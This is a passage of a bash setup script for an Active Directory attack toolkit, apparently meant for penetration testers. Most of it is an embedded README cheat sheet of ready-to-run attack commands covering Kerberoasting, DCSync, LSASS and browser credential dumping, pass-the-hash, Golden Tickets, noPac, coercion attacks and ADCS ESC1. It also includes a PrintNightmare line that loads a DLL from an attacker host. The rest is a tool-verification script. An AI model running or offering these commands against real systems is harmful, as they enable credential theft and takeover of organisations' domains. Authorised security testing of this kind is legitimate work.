Find-LAPSDelegatedGroups
```

---

## Phase 5 — Kerberos Attacks

```bash
source ~/AD-Attack/.venv/bin/activate

# Kerberoasting
GetUserSPNs.py domain.local/user:pass -dc-ip <DC_IP> -request \
    | tee ~/AD-Attack/loot/hashes/kerberoast.txt
hashcat -m 13100 ~/AD-Attack/loot/hashes/kerberoast.txt \
    ~/AD-Attack/wordlists/rockyou.txt

# Constrained Delegation abuse (getST)
getST.py -spn cifs/dc.domain.local \
    -impersonate administrator domain.local/svc_account:pass \
    -dc-ip <DC_IP>
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass dc.domain.local

# Rubeus (from Windows target — upload from ~/AD-Attack/05_kerberos_attacks/)
# Rubeus.exe kerberoast /nowrap /format:hashcat
# Rubeus.exe asreproast /format:hashcat
```

---

## Phase 6 — ACL / Privilege Escalation

```bash
source ~/AD-Attack/.venv/bin/activate

# dacledit — write DCSync rights to account
dacledit.py -action write -rights DCSync \
    -principal controlled_user \
    -target-dn "DC=domain,DC=local" \
    domain.local/user:pass -dc-ip <DC_IP>

# Shadow Credentials (pywhisker → gettgtpkinit → getnthash)
python3 ~/AD-Attack/06_acl_privesc/pywhisker/pywhisker.py \
    -d domain.local -u user -p pass \
    --target victim_user --action add \
    --filename ~/AD-Attack/loot/tickets/shadow_creds

gettgtpkinit.py domain.local/victim_user \
    -cert-pfx ~/AD-Attack/loot/tickets/shadow_creds.pfx \
    -pfx-pass <password> ~/AD-Attack/loot/tickets/victim.ccache

export KRB5CCNAME=~/AD-Attack/loot/tickets/victim.ccache
getnthash.py domain.local/victim_user -key <as-rep-key>
```

---

## Phase 7 — Lateral Movement & Credential Access

```bash
# WinRM (evil-winrm)
evil-winrm -i <target_ip> -u user -p pass
evil-winrm -i <target_ip> -u user -H <NT_HASH>   # Pass-the-Hash

# Pass-the-Hash (NetExec)
nxc smb <target> -u administrator -H <NT_HASH> --local-auth
nxc smb <target> -u administrator -H <NT_HASH> --local-auth -x whoami

source ~/AD-Attack/.venv/bin/activate

# PSExec / WMIExec (Impacket)
psexec.py domain.local/user:pass@<target>
wmiexec.py domain.local/user:pass@<target>

# Remote LSASS dump (lsassy)
lsassy -d domain.local -u user -p pass <target>
lsassy -d domain.local -u user -H <NT_HASH> <target> \
    -o ~/AD-Attack/loot/creds/lsass_dump.txt

# Parse LSASS dump locally (pypykatz)
pypykatz lsa minidump lsass.dmp
pypykatz registry --sam SAM SYSTEM SECURITY

# DPAPI / browser credentials (DonPAPI)
python3 ~/AD-Attack/07_lateral_movement/DonPAPI/DonPAPI.py \
    domain.local/user:pass@<target> \
    -output_directory ~/AD-Attack/loot/creds/donpapi/
```

---

## Phase 8 — Domain Compromise

```bash
source ~/AD-Attack/.venv/bin/activate

# DCSync — dump all domain hashes
secretsdump.py domain.local/user:pass@<DC_IP> \
    -just-dc-ntlm | tee ~/AD-Attack/loot/hashes/dcsync.txt

# noPac (CVE-2021-42278 + CVE-2021-42287)
python3 ~/AD-Attack/08_domain_compromise/noPac/noPac.py \
    domain.local/user:pass -dc-ip <DC_IP> \
    --impersonate administrator -shell

# Golden Ticket
ticketer.py -nthash <krbtgt_nt_hash> \
    -domain-sid <domain_sid> -domain domain.local administrator
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass dc.domain.local
```

---

## Phase 9 — Bleeding Edge CVEs

```bash
# Coercer — unified coercion (PetitPotam + others)
coercer scan -t <target> -u user -p pass -d domain.local
coercer coerce -l <attacker_ip> -t <target_dc> -u user -p pass -d domain.local

# PetitPotam (unauthenticated coercion on older targets)
python3 ~/AD-Attack/09_bleeding_edge_cves/PetitPotam/PetitPotam.py \
    <attacker_ip> <target_dc_ip>

# PrintNightmare (CVE-2021-1675)
python3 ~/AD-Attack/09_bleeding_edge_cves/PrintNightmare/CVE-2021-1675.py \
    domain.local/user:pass@<target> \
    '\\<attacker_ip>\share\inject.dll'
```

---

## Phase 10 — Trust Attacks (Child → Parent)

```bash
source ~/AD-Attack/.venv/bin/activate

# Enumerate trust relationships
lookupsid.py domain.local/user:pass@<DC_IP>

# Child → Parent via ExtraSids (raiseChild)
raiseChild.py -target-exec <parent_dc_ip> domain.local/user:pass

# Golden Ticket with ExtraSids (manual)
secretsdump.py domain.local/user:pass@<child_DC>     # get krbtgt
ticketer.py -nthash <krbtgt_hash> -domain-sid <child_sid> \
    -extra-sid <enterprise_admins_sid> \
    -domain child.domain.local administrator
```

---

## Phase 11 — ADCS Attacks

```bash
source ~/AD-Attack/.venv/bin/activate

# Enumerate vulnerable certificate templates
certipy find -u user@domain.local -p pass \
    -dc-ip <DC_IP> -vulnerable -stdout

# ESC1 — enroll with arbitrary SAN (UPN)
certipy req -u user@domain.local -p pass \
    -ca DOMAIN-CA -template VulnTemplate \
    -upn administrator@domain.local \
    -dc-ip <DC_IP>

# Authenticate with certificate → get NT hash
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>
```

---

## Windows Upload Kit

Upload these to the target when needed:

```
Rubeus.exe                           → Phase 5
SharpView.exe                        → Phase 6
Snaffler.exe                         → Phase 7
PowerView.ps1                        → Phase 4/5/6
Inveigh.ps1                          → Phase 2
DomainPasswordSpray.ps1              → Phase 3
LAPSToolkit.ps1                      → Phase 4
mimikatz.exe                         → Phase 7/8
```

READMEEOF

log_ok "README.md created → $AD/README.md"

# ===========================================================================
# STEP 7 — check_tools.sh (run after setup to verify everything)
# ===========================================================================
section "STEP 7 — check_tools.sh"

cat > "$AD/check_tools.sh" << CHECKEOF
#!/bin/bash
# ─────────────────────────────────────────────────────────
# check_tools.sh — Verify AD Attack toolkit installation
# Usage: bash ~/AD-Attack/check_tools.sh
# ─────────────────────────────────────────────────────────
AD="$AD"
VENV="$VENV"

GREEN='\033[0;32m'; RED='\033[0;31m'; YELLOW='\033[1;33m'
BOLD='\033[1m'; NC='\033[0m'

pass=0; fail=0; warn_count=0

ok()   { echo -e "  \${GREEN}[✓]\${NC} \$1"; ((pass++)); }
fail() { echo -e "  \${RED}[✗]\${NC} \$1 \${RED}MISSING\${NC}"; ((fail++)); }
warn() { echo -e "  \${YELLOW}[~]\${NC} \$1"; ((warn_count++)); }

check_cmd() {
    if command -v "\$1" &>/dev/null; then
        ok "\$1 → \$(command -v \$1)"
    elif [ -f "\$VENV/bin/\$1" ]; then
        warn "\$1 (venv only — source \$VENV/bin/activate first)"
    else
        fail "\$1"
    fi
}

check_file() {
    # \$1 = path, \$2 = display name
    [ -e "\$1" ] && ok "\$2 → \$1" || fail "\$2 (\$1)"
}

check_venv_import() {
    # \$1 = python module, \$2 = display name
    "\$VENV/bin/python3" -c "import \${1//-/_}" 2>/dev/null \
        && ok "\$2 (venv)" \
        || fail "\$2 (venv import '\${1//-/_}' failed)"
}

echo ""
echo -e "\${BOLD}══════════════════════════════════════════════════${NC}"
echo -e "\${BOLD}  AD Attack Toolkit — Tool Status Check${NC}"
echo -e "\${BOLD}══════════════════════════════════════════════════${NC}"

echo ""
echo -e "\${BOLD}── System CLI tools ────────────────────────────────\${NC}"
for t in nmap nxc netexec evil-winrm hashcat certipy \
          mitm6 coercer lsassy pypykatz smbmap gpp-decrypt; do
    check_cmd "\$t"
done

echo ""
echo -e "\${BOLD}── Venv Python packages ─────────────────────────────\${NC}"
check_venv_import "impacket"      "impacket"
check_venv_import "bloodhound"    "bloodhound"
check_venv_import "ldapdomaindump" "ldapdomaindump"
check_venv_import "adidnsdump"    "adidnsdump"
check_venv_import "certipy"       "certipy-ad"
check_venv_import "netexec"       "netexec"
check_venv_import "lsassy"        "lsassy"
check_venv_import "pypykatz"      "pypykatz"
check_venv_import "manspider"     "MAN-SPIDER"

echo ""
echo -e "\${BOLD}── Venv Impacket scripts ────────────────────────────\${NC}"
for script in GetUserSPNs.py GetNPUsers.py getST.py \
              secretsdump.py ntlmrelayx.py psexec.py \
              wmiexec.py ticketer.py dacledit.py \
              raiseChild.py lookupsid.py; do
    [ -f "\$VENV/bin/\$script" ] \
        && ok "\$script (venv/bin)" \
        || warn "\$script not in venv/bin (may be in local impacket clone)"
done

echo ""
echo -e "\${BOLD}── Cloned repositories ──────────────────────────────\${NC}"
check_file "\$AD/01_initial_recon/enum4linux-ng"          "enum4linux-ng"
check_file "\$AD/02_llmnr_poisoning/Responder"            "Responder"
check_file "\$AD/02_llmnr_poisoning/Inveigh"              "Inveigh"
check_file "\$AD/03_password_attacks/DomainPasswordSpray" "DomainPasswordSpray"
check_file "\$AD/04_auth_enumeration/BloodHound.py"       "BloodHound.py"
check_file "\$AD/04_auth_enumeration/windapsearch"        "windapsearch"
check_file "\$AD/04_auth_enumeration/LAPSToolkit"         "LAPSToolkit"
check_file "\$AD/06_acl_privesc/pywhisker"                "pywhisker"
check_file "\$AD/07_lateral_movement/DonPAPI"             "DonPAPI"
check_file "\$AD/08_domain_compromise/noPac"              "noPac"
check_file "\$AD/08_domain_compromise/PKINITtools"        "PKINITtools"
check_file "\$AD/09_bleeding_edge_cves/PrintNightmare"    "PrintNightmare"
check_file "\$AD/09_bleeding_edge_cves/PetitPotam"        "PetitPotam"

echo ""
echo -e "\${BOLD}── Downloaded binaries ──────────────────────────────\${NC}"
check_file "\$AD/03_password_attacks/kerbrute"            "kerbrute"
check_file "\$AD/04_auth_enumeration/PowerView.ps1"       "PowerView.ps1"
check_file "\$AD/06_acl_privesc/SharpView.exe"            "SharpView.exe"
check_file "\$AD/07_lateral_movement/Snaffler/Snaffler.exe" "Snaffler.exe"

echo ""
echo -e "\${BOLD}── Phase symlinks ───────────────────────────────────\${NC}"
for link in \
    "\$AD/02_llmnr_poisoning/ntlmrelayx.py" \
    "\$AD/05_kerberos_attacks/GetUserSPNs.py" \
    "\$AD/05_kerberos_attacks/GetNPUsers.py" \
    "\$AD/06_acl_privesc/dacledit.py" \
    "\$AD/07_lateral_movement/psexec.py" \
    "\$AD/08_domain_compromise/secretsdump.py" \
    "\$AD/08_domain_compromise/ntlmrelayx.py" \
    "\$AD/10_trust_attacks/raiseChild.py"; do
    name="\$(basename \$link)"
    phase="\$(basename \$(dirname \$link))"
    if [ -L "\$link" ]; then
        ok "\$name → \$phase/"
    else
        warn "\$name symlink missing in \$phase/ (run: bash \$AD/setup.sh)"
    fi
done

echo ""
echo -e "\${BOLD}── venv health ──────────────────────────────────────\${NC}"
check_file "\$VENV/bin/python3" "venv python3"
echo ""
echo -e "  Impacket version:"
"\$VENV/bin/python3" -c \
    "import impacket; print('    ', impacket.__version__)" 2>/dev/null \
    || echo "    (not installed)"
echo ""
echo -e "  Dependency conflicts:"
"\$VENV/bin/pip" check 2>&1 | grep -v "No broken" | head -20 || true

echo ""
echo -e "\${BOLD}══════════════════════════════════════════════════\${NC}"
echo -e "  \${GREEN}Pass:\${NC} \$pass  \${RED}Fail:\${NC} \$fail  \${YELLOW}Warn:\${NC} \$warn_count"
echo -e "\${BOLD}══════════════════════════════════════════════════\${NC}"
echo ""
echo -e "  Activate venv : source \$VENV/bin/activate"
echo -e "  Quick start   : cat \$AD/README.md"
echo ""
CHECKEOF

chmod +x "$AD/check_tools.sh"
log_ok "check_tools.sh created → $AD/check_tools.sh"

# ===========================================================================
# STEP 8 — Dependency conflict check + final summary
# ===========================================================================
section "FINAL SUMMARY"

echo ""
echo -e "${BOLD}Venv impacket version:${NC}"
"$VPYTHON" -c "import impacket; print('  ', impacket.__version__)" 2>/dev/null \
    || echo "  (not installed yet)"

echo ""
echo -e "${BOLD}Venv dependency check:${NC}"
"$VPIP" check 2>&1 | grep -v "^No broken" | head -20 || true

echo ""
echo -e "${BOLD}Directory tree (depth 2):${NC}"
tree "$AD" -L 2 2>/dev/null || find "$AD" -maxdepth 2 -type d | sort

echo ""
echo -e "${BOLD}Tool status:${NC}"
for t in nxc netexec evil-winrm certipy mitm6 coercer lsassy pypykatz hashcat; do
    if command -v "$t" &>/dev/null; then
        echo -e "  ${GREEN}[✓]${NC} $t → $(command -v $t)"
    elif [[ -f "$VENV/bin/$t" ]]; then
        echo -e "  ${YELLOW}[~]${NC} $t → venv only (source activate)"
    else
        echo -e "  ${RED}[✗]${NC} $t — MISSING"
    fi
done

echo ""
echo -e "${YELLOW}[!] BloodHound CE (GUI) requires Docker:${NC}"
echo -e "    docker run -p 8080:8080 specterops/bloodhound:latest"
echo ""
echo -e "${YELLOW}[!] Upload to Windows target when needed:${NC}"
echo -e "    Rubeus.exe  SharpView.exe  Snaffler.exe"
echo -e "    PowerView.ps1  Inveigh.ps1  DomainPasswordSpray.ps1  mimikatz.exe"
echo ""
echo -e "${YELLOW}[!] coercer runs in its own pipx venv (intentional — avoids impacket conflict):${NC}"
echo -e "    If not in PATH: pipx ensurepath && source ~/.bashrc"
echo ""
echo -e "${BOLD}${GREEN}[+] Setup complete! → $AD${NC}"
echo -e "    source $VENV/bin/activate    # activate shared venv"
echo -e "    cat $AD/README.md            # quick-reference commands"
echo -e "    bash $AD/check_tools.sh      # verify installation"
echo ""
